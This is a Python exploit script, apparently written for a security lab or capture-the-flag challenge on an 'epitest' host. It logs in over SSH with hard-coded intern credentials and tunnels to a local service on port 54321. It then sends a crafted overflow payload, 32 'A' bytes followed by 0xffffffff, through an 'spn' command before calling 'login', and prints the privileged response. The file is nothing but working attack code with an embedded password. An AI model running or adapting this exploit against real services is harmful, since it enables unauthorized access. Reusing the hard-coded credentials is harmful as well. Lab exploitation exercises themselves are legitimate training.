#!/usr/bin/env python3
import paramiko
import socket
import time
import sys

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "intern",
        "EC0rp1sGr34t"
    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    transport = client.get_transport()
    channel = transport.open_channel("direct-tcpip", ("127.0.0.1", 54321), ("127.0.0.1", 0))
    channel.settimeout(20)
    time.sleep(1); channel.recv(1024)
    channel.send(b'id test\n'); time.sleep(1); channel.recv(1024)
    channel.send(b'clear\n'); time.sleep(1); channel.recv(1024)
    channel.send(b'spn ' + b'A'*32 + b'\xff\xff\xff\xff' + b'\n'); time.sleep(1); channel.recv(1024)
    channel.send(b'login\n'); time.sleep(5)
    full = b''
    while True:
        try:
            chunk = channel.recv(4096)
            if not chunk: break
            full += chunk
        except: break
    print(full.decode(errors='replace'))
    channel.close()
    client.close()

if __name__ == "__main__":
    main()
